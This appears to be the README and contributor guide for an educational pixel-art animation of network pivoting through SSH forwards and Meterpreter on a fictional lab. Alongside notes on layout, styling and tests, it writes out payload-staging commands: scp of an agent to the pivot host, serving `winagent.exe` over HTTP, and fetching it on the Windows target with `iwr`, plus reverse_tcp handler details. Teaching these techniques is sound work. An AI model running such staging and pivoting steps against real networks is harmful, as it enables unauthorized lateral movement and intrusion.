# Pivot traffic simulator

An interactive, step-through animation that shows how traffic moves through tunnels and port forwards when pivoting: SSH `-L`, `-D` (SOCKS) and `-R`, plus Meterpreter autoroute with `socks_proxy`, `portfwd` and `portfwd -R`. It is dressed as a pixel-art RPG, "Pivot Quest". A hooded operator narrates each step from a dialog box. Envelope packets travel between three sprite hosts on a tiled world map. Alongside, an event log and a live table of TCP connections show who listens, who dials, and what each receiver sees.

It is a static site with no build step. GitHub Pages publishes only the `docs/` folder, so this file, the README, `tests/` and `.github/` stay off the site.

## Example lab

| Host | Role | Addresses |
|---|---|---|
| kali | attacker | 203.0.113.10 |
| jump01 | dual-homed pivot | eth0 198.51.100.20, eth1 10.40.10.5 |
| ws01 | internal Windows target | 10.40.10.30 |

The internal network is 10.40.8.0/22, which the attacker cannot route to. The reachable side uses the RFC 5737 documentation ranges. Keep new scenes on this same lab so the scenes stay comparable.

## Code layout

There is no framework and no build step. The files load as classic `defer` scripts, not ES modules, so opening `docs/index.html` straight from disk (`file://`) still works. The paths below are inside `docs/`, except `tests/`.

- `index.html`: the markup and the `<script>` tags. The order of the scene tags is the order of the quests. The markup covers:
  - a slim header: the logo and subtitle. Quests are never chosen from the header.
  - the quest log (`#qlog`, filled into `#tabs`): one chapter per scene group (`g`), in scene order. Each quest is a link to its hash, with the furthest step seen in this visit; a quest seen to its last step shows a tick. From 1760 px the log is a sticky sidebar left of the game window. Below that it is a menu that opens under the Quests button in the title bar and closes on a pick, Esc or a click outside.
  - the game window, which keeps the map, the narration, the command and the controls in view together:
    - the title bar: the Quests button (menu mode only), the quest title and key
    - the world map: the SVG floor pattern and its empty layers. It never grows past its design height (480 px); the floor tiles run past the viewBox, so a letterboxed map still shows floor around it. Below 780 px it scrolls sideways inside its frame: `follow()` eases the scroll toward the moving packet, until you touch or scroll the map yourself, and on a portrait screen a sticky line at the top says "Rotate to see the whole map."
    - the operator's dialog box: the portrait beside the Operator name tag, the step label and the heading, then the text, then the terminal. The terminal is always there and fills the rest of the panel, with a title bar holding Copy; a step without a command says so.
    - the control bar: previous, Autoplay, Next (the primary button), and the step buttons (steps behind you are filled in). At the far end are the sim clock and Replay step, which reruns the current step's packets; keeping them together shows that Replay step resets that clock, not the quest. Autoplay is a toggle (`aria-pressed`): while it runs it latches down and shows a pause icon, and its label stays "Autoplay". When the bar doesn't fit on one row, `fitSim()` makes it two: Previous, Autoplay and Next with the clock and Replay step at the right end, then the step buttons on their own row. On a phone, the clock and Replay step take a row of their own. It runs on every quest change and resize, since the number of steps sets the width. The arrow keys step too; Previous and Next say so in their tooltips.
  - From 1200 px the operator panel sits to the right of the map, with the control bar across both. The map takes its full 1000 px first; below 1440 px the panel gets at least 430 px. Below 1200 px the panel sits under the map, and the connection and event tables stack too. The target is a 1920×1080 laptop: the whole game window shows without scrolling at 1920×960, 1536×730 and 1440×800.
  - the connection and event tables
  - the compendium: the comparison table, the rule of thumb, the references, and the legal note with the repository link on its right
- `styles.css`: all styles. The page is light only: every colour is a plain token on `:root`, in a muted parchment palette.
  - Lines have one weight. Every outline, divider and SVG frame (cards, chips, ports, connection wires, the docking squares) is 4 px; only tiny marks such as legend squares and type badges use 2 px. Small SVG tags (zone names, the tunnel label, wire numbers) are solid fills with no stroke. A 4 px line stays whole at device scales 1, 1.25, 1.5 and 2; a 3 px or 2.5 px one does not. Don't add 3 px lines.
  - A free-standing box (panel, portrait, terminal, button) has the notched 4 px outline from `--px-o`. Panels add only a hard drop shadow, never a bevel, so all four edges look the same; buttons keep their bevel. A press, or a latched toggle, flips the bevel in place: no button ever moves or changes size, so a row of buttons stays level. Regions inside the game window meet at 4 px dividers, and nothing straddles a divider: name tags sit on panel outlines, or inline as the Operator tag does.
  - Spacing has one set of values. Inside the game window each region insets its content 14 px from the sides. Free-standing panels inset 20 px, a name tag's text lines up with that inset, and panels sit 30 px apart. Table headers stay on one line from 1000 px.
  - Text has the same space on opposite sides of every tag, badge and button, measured to the ink: the top of the capitals, the baseline, and the outer edges of the first and last letters. Descenders don't count. Don't set this space by eye in CSS padding: SVG tags get it from `fitTag()`, HTML badges and name tags from `padInk()`, and a button's label sits in a `<span>` trimmed to its capitals with `text-box`, with `trimSides()` cancelling its side bearings. Each icon's viewBox is cropped to its drawn pixels; the pause icon is the same size as play.
  - Everything sits on whole pixels. The browser paints text from a whole pixel, with its baseline rounded, so a box at a fraction of a pixel splits the space around its text unevenly. Every line height is a whole number of px, never a ratio; `fitDialog()` keeps the dialog's height even; and the scaled map's height is rounded up. When two boxes are centred against each other, keep the difference in their heights even: the step buttons are 36 px with 21 px digits for that reason, and a wire's number sits on an 18-unit square, so it shares one centre with its 4-unit wire and 8-unit docking squares. A badge in a table cell is moved onto the grid by `snapX()`.
- `engine.js`: the sprite ticker, the geometry, the world drawing, the router, the validator, the animation and the dialog box.
- `assets/sprites/<component>/<anim>/NN.webp`: the sprite frames, at 320 px, as lossless WebP. Each animation has four frames; the character's `face_right` pose has one. Convert a new frame with `cwebp -z 9 -exact`, which keeps every pixel. `assets/favicon.png` is the teal packet as a PNG, because not every browser takes a WebP favicon.
- `assets/fonts/fonts.css`: VT323 and Press Start 2P, inlined as `data:` URIs, because browsers refuse font files opened from `file://`. Each is the Latin subset Google Fonts serves, byte for byte; the comment at its top gives each source URL and hash. The OFL licences sit beside it.
- `tests/smoke.mjs`: plays every step of every quest to the end in headless Chromium, over HTTP and from `file://`. It fails on any console error or warning, uncaught error, failed or 4xx request, request to another site, or font that didn't load. `.github/workflows/check.yml` runs it on every pull request and on pushes to `main`.
- `scenes/<id>.js`: one scene per file. Each file registers itself with `(window.PIVOT_SCENES ||= []).push({...})`.

To add a scene, add `scenes/<id>.js` and a `<script>` tag before `engine.js`.

### Scenes

Each scene has these fields:

- `id`: the URL hash. Don't reuse an element id, or the quest link would scroll to it.
- `g`: the quest log chapter
- `tab`, `title`, `key`: display text. `tab` is at most 15 characters, so the sidebar fits it beside its tick. A `title` reads "what it is: the commands", and the engine marks each command after the colon (split on " + ") as code. `key` is at most 140 characters.
- `tl`: the tunnel label: the protocol only, such as `SSH` or `Meterpreter`. It must keep 8 units clear of both cards in the 100-unit gap, and `drawWires()` reports one that doesn't.
- `app`: the event-list Type for `data` flights
- `cmp`: the scene's row in the comparison table, one string per column
- `dimW`: greys out the target
- `chips`: the processes inside each host
- `steps`: the steps of the scene

A chip is one process. It is written as `{h:'A'|'P'|'W', s:slot 0-2, t:process name, sk:second line, l:1 if sk is a listening socket, n:note under the chip}`. When one process has two roles, such as msfconsole running both a handler and `socks_proxy`, give it one chip per role and name both after the process (`msfconsole · handler`).

### Steps

Each step has these fields:

- `h` / `x`: the heading and the explanation, as HTML whose only markup is `<code>`. `x` is at most 240 characters of text, so it fits the dialog box.
- `cmd`: the commands, one per line. Each line starts with the prompt of the shell it is typed into: `kali$`, `jump01$`, `msf >`, `meterpreter >` or `PS C:\>` (PowerShell on ws01), then a space. The prompt says where the command runs, so don't add "# on the pivot" comments. The dialog shows the prompts in their own column. A trailing `# comment` is shown muted. Copy leaves out both. All of a step's commands run on one host: kali (`kali$`, `msf >`, `meterpreter >`), jump01 or ws01. When the story moves to another host, start a new step.
- `cr` / `lr`: chips to remove (a process that exited) and connection ids to remove (a connection that closed). They apply before the step's own `ca` and `la`.
- `ca`: chips to add
- `la`: rows to add to the connection table, each as `[id, 'tun'|'loc'|'new'|'file', from, to, note, [fromChip, toChip]]`. The last element names the two processes at the ends, and every row is drawn as a persistent, numbered wire between them. A `tun` row is drawn as the tunnel: a teal band with a moving centre line, and the `tl` label sits above each cable it rides.
- `rl`: per-chip overrides, `{chipId: {t?, sk?, l?, n?}}`. These carry forward.
- `hl`: chips to highlight
- `f`: packet flights

A flight is written as `{p:[anchors], t:label, k:'tun'|'loc'|'new'|'data'|'file', x:1 if dropped, xt:drop text, par:1 to run with the previous flight, y:event type override}`.

Anchors are usually just chip ids, such as `['a1','a2','p1','w1']`. The router inserts the NIC ports between hosts. Name a fixed point only where the path must end somewhere other than a process:

- `Ae`, `Pl`, `Pr`, `We`: the NIC ports. Use these for packets the kernel answers, such as an RST or an ICMP echo.
- `Ak`, `Wk`: the kernel of kali or ws01, for a "no route" attempt. With no route, the sender's own kernel refuses the packet before it reaches any port (`connect()` fails with "Network is unreachable"), so the attempt leaves its process the way a connection would, down the lane toward the port, and drops at a small red X short of the port: `{p:['a1','Ak'],k:'new',x:1,xt:'no route'}`. The packet shakes at the X, then bursts like an arriving packet and fades, its trail stays whole, and its drop text sits under the process.

A file copy is modelled like any other traffic: scp is a chip on the host that runs it, the copy is a `file` row in the Links table ("File copy") from scp to sshd on jump01, and its packets are `file` flights between those two chips, drawn as gold packets. When the copy ends, the next step removes the scp chip with `cr` and the row with `lr`. ws01's download from the web server on jump01 is a `file` row too, and its flights set `y:'HTTP'` so the event log types them HTTP. A `file` wire runs like any connection, and wire numbers sit above every wire.

### Engine

- **Sprites.**
  - Any element with `data-spr="<component>/<anim>"` shows that animation, and one ticker (`TICK`, 140 ms) advances them all.
  - `data-still` pins frame 00, and `data-once` plays an animation once and holds its last frame. `setSpr()` changes an element's animation.
  - With reduced motion the ticker never starts, so every sprite rests on frame 00.
- **Geometry.** `HOST`, `NIC`, `SY`, `CY` and `CARD` describe the lab in a 1000×480 viewBox. `ART` holds each device sprite's art centre inside its 320 px frame, measured from the opaque pixels of every frame, so `drawLab()` can centre the art in its icon box; measure it again if the sprites change. The chip slots in `SY` are 44 units apart, so a link between two processes on one host has room to show. Chips sit centred in their card: `card()` insets them by `PAD` (26) on both sides, and a side that faces a cable carries its lane down the middle of that inset, so give a card more width rather than trimming one side. The three cards share one width, `CW` (250), with `GAPW` (100) between them; it follows the widest chip text on any card, now kali's, so check that before narrowing it, and keep a chip's text within it. `ZONE` frames the cards with equal margins, meeting under the pivot's centre. The map is centred in the viewBox, 24 units from the zone dashes to the top and to the bottom. Keep `CY`, `SY` and `CARD.y` even: packets move on a 2-unit grid, so an odd height puts them a unit off the cable. Zone outlines are drawn by `zoneOutline()` as 4-unit pixel dashes, not an SVG `stroke-dasharray`: every corner is a solid L, and each side spreads whole dashes evenly between its corners, so the two zones' facing sides line up. Cards and zone tags sit 10 units inside the dashes on every side. Every card reads the same way: the hostname, as in its shell prompt, then "role · OS family", then its NICs, and the text block is centred in the header, as the icon is. Every tag on the map (zone names, NO ROUTE, the tunnel label, packet labels) is 17 px text with `TAGP` units of space on every side, so they share one plate height. `drawLab()` draws the zones, cards, device sprites, cables and ports from these constants.
- **Cables and connections.** A cable is the physical link: a thin muted line, with a small hollow port at each NIC. It stays quiet so the connections drawn over it stand out. Each connection is a coloured line with a square where it docks on each process; the tunnel is the bold teal band. A file copy is a gold wire. Every connection runs down the middle of its lanes and through the centre of the ports, so no two connections may share a stretch of line; a scene orders its steps to keep them apart. Each wire's number sits on its longest stretch that is clear of every process and every other number. A packet leaves a trail that fades to a faint line (`TRAIL`) and stays until the step changes or is replayed, so a step you missed still shows where its packets went; a refused packet's trail doesn't fade.
- **`route()` and `expand()`.**
  - Paths to another host leave a chip from its side, run along a lane inside the card to the cable, and go out through the port.
  - Two chips on one host are joined by a short vertical link through the gap between them, centred on both chips. Every such link on a host takes that middle, so `validate()` reports two connections on one host that span the same gap.
  - A data flight rides the connections it crosses, so it follows their wires hop by hop; a hop with no row (two roles of one process) runs down the middle. `routeFlight()` routes every flight.
  - Wires and trails sit under the chips. Their ends are trimmed to the chip edges, so packets dock at the process.
  - The receiving chip flashes when a packet arrives or passes through.
  - Device sprites follow the traffic. The host that holds a packet's destination shows `receive`, any other host the packet is inside shows `transmit`, and `dimW` shows the target as `disconnected`.
- **`validate()`.** It runs on load and calls `console.error` in these cases:
  - a flight, `hl`, `rl` or wire uses a chip that is not on the map, or `cr`/`lr` removes something that isn't there;
  - two chips share a slot;
  - a same-host link would cross another chip, two connections on one host would overlap, or two connections share a stretch of line;
  - a `key` is over 140 characters, a `tab` over 15, or an `x` over 240;
  - a command line doesn't start with one of the prompts, or one step's commands run on two hosts.
- **Rendering.**
  - `stateAt()` builds a step's state by replaying the steps before it.
  - `play()` animates the flights and fills the event list. A step's packets wait for its text: `render()` calls `clear()`, which resets the map, the clock and the event list, and `say()` starts `play()` when the typing is done. Reading text while packets move splits your attention, so you read first, then watch.
  - The typewriter and the packet clock both start on the first frame drawn while the page is visible, so a quest opened in a background tab doesn't play unseen.
  - `render()` redraws everything for the current step.
- **Dialog box.**
  - `fitDialog()` measures every step of the current quest. The text block gets the height of the longest text, so the terminal always starts at the same place. The dialog gets the height of the largest step, so the control bar never moves, and the terminal fills what is left. It runs on every scene change and on resize.
  - The portrait plays `connect_cable` on the step where a `tun` row first appears, `type` on any other step with a `cmd`, and `face_right` otherwise.
  - `say()` types the explanation over a transparent full copy in `#sx`, which keeps the box's size and gives screen readers the whole text.
  - The ▼ button, a click on the text, or Replay step finishes the typing and starts the packets; pressing ▼ again goes to the next step.
- **Fonts.**
  - VT323: everything you read, including body text, headings, buttons, the quest log, tables, code and every SVG label. Its digits stay clear, which matters for IPs and ports. It has one weight, so `<b>` is drawn as a gold marker stroke.
  - Press Start 2P: only the logo, the panel name tags and the compendium heading, never below 12 px and never in the SVG.
  - SVG labels are measured, so `start()` waits for the fonts, for 2.5 s at most.
- **Tags.** `inkOf()` measures a label's ink. The capitals' top and bottom come from the font outline on a canvas, at 1000 px for precision. SVG text is drawn with `geometricPrecision`, unhinted, so the outline gives its side edges too. HTML text is hinted: each glyph's advance is rounded and its ink can sit most of a pixel from the outline, so `glyphInk()` draws the first and last letters on a canvas at their real size and scale, which matches the page's pixels at scales 1 and 2, and the advances come from layout. `fitTag()` sizes an SVG tag's rect around its text, with the baseline on a whole unit. `padInk()` sets an HTML badge's padding; a probe of no height reads where its line puts the baseline. Both give the box a whole height. Press Start 2P's capitals stop 0.125 em above the baseline, so `text-box` trimming can't centre them; that is why the name tags use `padInk()`. `fitInk()` refits every HTML label at start and on resize, which also catches a zoom. A hidden label can't be measured, so it is skipped: opening the quest menu fits its name tag, and a resize fits the Quests button when it appears.

## Security and speed

The page loads nothing from other sites. A Content Security Policy in `index.html` holds it to that: scripts, styles and images come only from the site itself, and fonts only from `data:` URIs.

- Don't write inline `<script>`, event-handler attributes such as `onclick=`, or `style="..."` in markup, including markup that `engine.js` builds. Put the style in `styles.css`. Setting `el.style` from a script is allowed.
- Don't load anything from another site. If a change really needs one, widen the policy for that one source in the same change.
- GitHub Pages can't send headers, so the policy is a `<meta>` tag. A `<meta>` policy can't set `frame-ancestors`, and adding it only logs an error.
- Only `docs/` is published. Keep anything that isn't part of the page, such as tooling and notes, outside it.
- The repo and the site are public, so never commit a secret. `.gitignore` covers env files, keys and local settings.
- The test's dependencies are pinned in `tests/package-lock.json`, and npm never runs install scripts there (`tests/.npmrc`). The workflow's actions are pinned to commit SHAs and only read the repo. Dependabot proposes updates monthly, a week after each release.

## Content rules

- Every explanation tells what happens in plain words: which program listens, which program connects to it, and whose address the receiver sees. The map and the tables already show every address and port, so name them only when they are the point of the step.
- Keep text short. Each explanation is two or three sentences, and the validator enforces the limits. Aim for 200 characters or fewer: the dialog box is sized to a quest's longest text, and longer texts make the terminal shorter.
- Write for someone starting out:
  - Call the hosts what the map calls them: kali, jump01 and ws01, in lower case like their shell prompts, even at the start of a sentence. "You" is the person at the keyboard.
  - Teach one idea per step. Use as few terms as you can, and explain each one the quest needs where it first appears. Every quest can be opened directly, so each one explains its own terms and never leans on another quest ("as with ssh -D", "as before"). There is no glossary.
  - Tell the step in the order things happen. Don't decode a command flag by flag ("-L 15432:localhost:5432 means: listen on..."): say what the command makes happen, and use a number from it only where it ties the command to the map, such as the port ssh opens on kali.
  - Bring in a term through what it does, in the sentence where it first acts: "You start a handler that listens on port 4443 of kali and waits for the payload." Don't stack definitions onto a sentence with commas and colons ("Meterpreter, Metasploit's agent on jump01, is connected to kali, and that session is the tunnel"), and don't open a step with a definition ("A channel is one lane inside the tunnel").
  - Mark as `<code>` what you would type or find in a file, quoted as it is: a command you run (`ss`, `netstat -antp`, `sessions -i 1`), a flag (`-L`, `-sT`), a setting and its value (`GatewayPorts`, `clientspecified`), a Metasploit module or command (`autoroute`, `portfwd`), a file (`pivot_agent`), a function (`connect()`) and a word taken from a command (`localhost`). A flag goes with its command when the two are named together (`ssh -D`). Programs acting in the story stay plain, as the map writes them: ssh, sshd, psql, nmap, proxychains, xfreerdp, msfconsole, Meterpreter, PostgreSQL. So do hosts, addresses and ports. The rule holds in headings, quest titles, the rule of thumb and the references; the quest log, the map, the packet labels and the tables have no code marks.
  - Use one word for one thing. A program "listens" or "connects to"; don't vary it with "dials", "calls", "hits" or "reaches". Say "tunnel" for the SSH connection or Meterpreter session that carries the others.
  - Leave system calls, protocol message names and wire-level terms (connect(), `direct-tcpip`, `tcpip-forward`, channel, TLV, SYN-ACK, RST, loopback) to the packet labels and the tables.
  - A chip's name must match the command on screen. If the command changes tool, rename the chip with `rl` for that step.
  - If a step needs both a connection and its reply chain, split it into two steps.
- Each quest opens with the problem it solves: something on kali (or ws01) tries and fails, and a "no route" drop or a refusal shows why. The text is in the operator's quest voice and starts from the target, never from jump01: its first sentence names what you are after ("Your target is ws01, deep in the internal network."), and the reverse quests add there that you can run commands on ws01. Then the attempt fails, and the text ends with the access you start with and why jump01 can help: "You hold an ssh login on jump01, which has a second network card on ws01's network." The heading still names the failure. That access is a given, so the quests never show how it was won.
- A step that moves no packets must change the map or show something the map can't, such as a config setting (`GatewayPorts`). Don't add a step that only runs `ifconfig` or `ss` to show what the cards and chips already show.
- From there, a quest shows every command you'd type, in order, including setup such as a handler. A handler that later steps type past runs as a job (`run -j`). Every payload follows one order: start its handler, then build it, copy it to its host and run it, each host in its own step. A copy may not share a line with another connection, so it happens before the tunnel opens, or rides the tunnel. `pivot_agent` goes to jump01 before the tunnel, with `kali$ scp pivot_agent operator@198.51.100.20:` over your ssh account. ws01 can't reach kali, so `winagent.exe` stops at jump01 first. In ssh-remote, scp copies it there before `ssh -R`; in msf-reverse, the session is already up, so `meterpreter > upload winagent.exe` sends it through the tunnel. Then, in its own step, `jump01$ python3 -m http.server 8080` serves it, and in the next, `PS C:\> iwr http://10.40.10.5:8080/winagent.exe -OutFile winagent.exe` fetches it from jump01's internal address. Don't fetch it with scp on ws01: from a remote shell, Windows' scp can't prompt for the password, so the login fails. The forward step removes the web server's chip with `cr`; in msf-reverse the server borrows slot 1 until `portfwd -R` takes it. Both reverse quests copy, serve, fetch, open the forward, then run.
- Every Meterpreter quest opens its own tunnel in the same three steps: "The handler waits for jump01", "scp copies `pivot_agent` to jump01", then "jump01 connects to kali". sshd is on jump01's card from step 1, since you can log in with ssh. This is the counterpart of the `ssh` login.
- Each SSH quest and its Meterpreter twin tell the same story in the same order, so the two can be compared. The Meterpreter one adds the three tunnel steps. The reverse twins use the same payload (`windows/x64/meterpreter/reverse_tcp`, `winagent.exe`) and ports: jump01 listens on 9001, and the handler on kali on 4444.
- Avoid the patterns in Wikipedia's [Signs of AI writing](https://en.wikipedia.org/wiki/Wikipedia:Signs_of_AI_writing):
  - "not X, but Y" contrasts and "Y rather than X". Say what is true: "ws01 sees the connection coming from jump01."
  - lists of three used for effect. A path that really has three hops is fine.
  - inflated or stock words such as "crucial", "key", "pivotal", "seamless", "robust", "leverage", "matters", "additionally", "highlight", "underscore", "ensure", "enhance", "foster", "practical", "clearer" or "quietly".
  - "serves as", "stands as", "features" or "offers" where "is" or "has" will do.
  - vague links such as "associated with" or "in connection with". Say who does what.
  - elegant variation: a new synonym each time a thing comes back. Call it by the same name.
  - trailing "-ing" phrases that add a comment, such as ", ensuring that..." or ", highlighting...".
  - placeholders such as `<user>` or `<pass>` left in a command. Use the lab's own values (`operator`), and let a tool prompt for a password.
  - sentences that all run the same length. Mix short ones in.
  - bold for emphasis, em dashes, and curly quotes or apostrophes. Use straight quotes ' and ", escaped as \' inside the scene strings.
- Every claim needs a primary source: man pages, RFCs, and the tools' own docs.
- The References section lists only the core sources, one short line each. Add one only for a new tool.
- Keep the "authorized testing only" note: the closing line of the compendium.

## Roadmap

1. Add scenes for:
   - `chisel`: SOCKS over HTTP/WebSocket
   - `socat`: a relay
   - `sshuttle`
   - `ligolo-ng`: a TUN interface, so raw packets such as ICMP and SYN scans do cross the tunnel, unlike every SOCKS technique

   Add a "carries raw IP?" column to the comparison table.
2. Improve the phone layout. Below 780 px the map scrolls sideways inside its frame (it never goes under 780 px, or its labels would be too small to read). For now `follow()` scrolls it to keep the moving packet in view, and a portrait screen shows "Rotate to see the whole map." A real fix is a portrait layout with the hosts stacked top to bottom, which needs its own geometry.

## Verify

Check every change before you call it done:

1. Run the smoke test: in `tests/`, `npm ci`, `npx playwright install chromium`, then `npm test`. It covers step 4 for every step of every quest. For the other checks, open `docs/index.html` in a headless browser with the same Playwright.
2. Serve `docs/` over HTTP (for example with `python3 -m http.server -d docs`), so that a missing sprite shows up as a 404. Then, for every scene id, open `index.html#<id>`, click through to the last step, and screenshot it mid-animation at 1280 px and at 390 px wide.
3. To compare screenshots pixel for pixel, use a viewport tall enough for the page, without `fullPage`: a full-page screenshot fires a resize, the resize handler refits the labels, and the event log's columns can then settle 1 px differently from run to run. Look at the screenshots. Labels must not overlap the device cards, the panels and tables must not overflow, and the terminal and the control bar must stay put through every step of a quest. At 1920×960 the whole game window must be on screen at load; at 1440×800 and 1536×730 it must fit the screen.
4. Fail on any console error, uncaught page error, or failed or 4xx request. The scene validator reports through `console.error`, so stepping through every step also checks the scene data.
5. Check that these still work:
   - hash routing and arrow-key stepping
   - the ▼ button: the first press finishes the typing and starts the packets, the second goes to the next step
   - a step's packets start only after its text finishes, on load, on a quest pick and on every step; the smoke test checks this on step 1
   - Autoplay, Replay step and Copy; no control-bar button moves when it is held down or when Autoplay toggles
   - the quest log: one chapter per scene group, in scene order; a sidebar at 1920 px, a menu at 1536 px that closes on a pick, Esc or an outside click, and returns focus to the Quests button
   - reduced motion: the text shows at once, and every sprite rests on frame 00
6. Check the type:
   - no element renders in a font other than VT323 or Press Start 2P
   - Press Start 2P appears only on the logo, the name tags and the compendium heading, at 12 px or more
7. Check the space around text, at device scales 1, 1.25, 1.5 and 2. For every tag, badge, name tag, button, quest entry and table header, take a screenshot with the text drawn and one without it; the pixels that change are the ink, and each edge counts a partly covered row or column by its coverage. Swap every letter for H to measure the vertical space. Opposite sides must match within one device pixel at scales 1 and 2, and within one CSS pixel at 1.25 and 1.5, where whole CSS pixels fall between device pixels and the browser snaps box edges and text separately.

SVG `<filter>` ids and HTML ids share one namespace, so never reuse an id. Shadows use CSS `filter: drop-shadow()`.
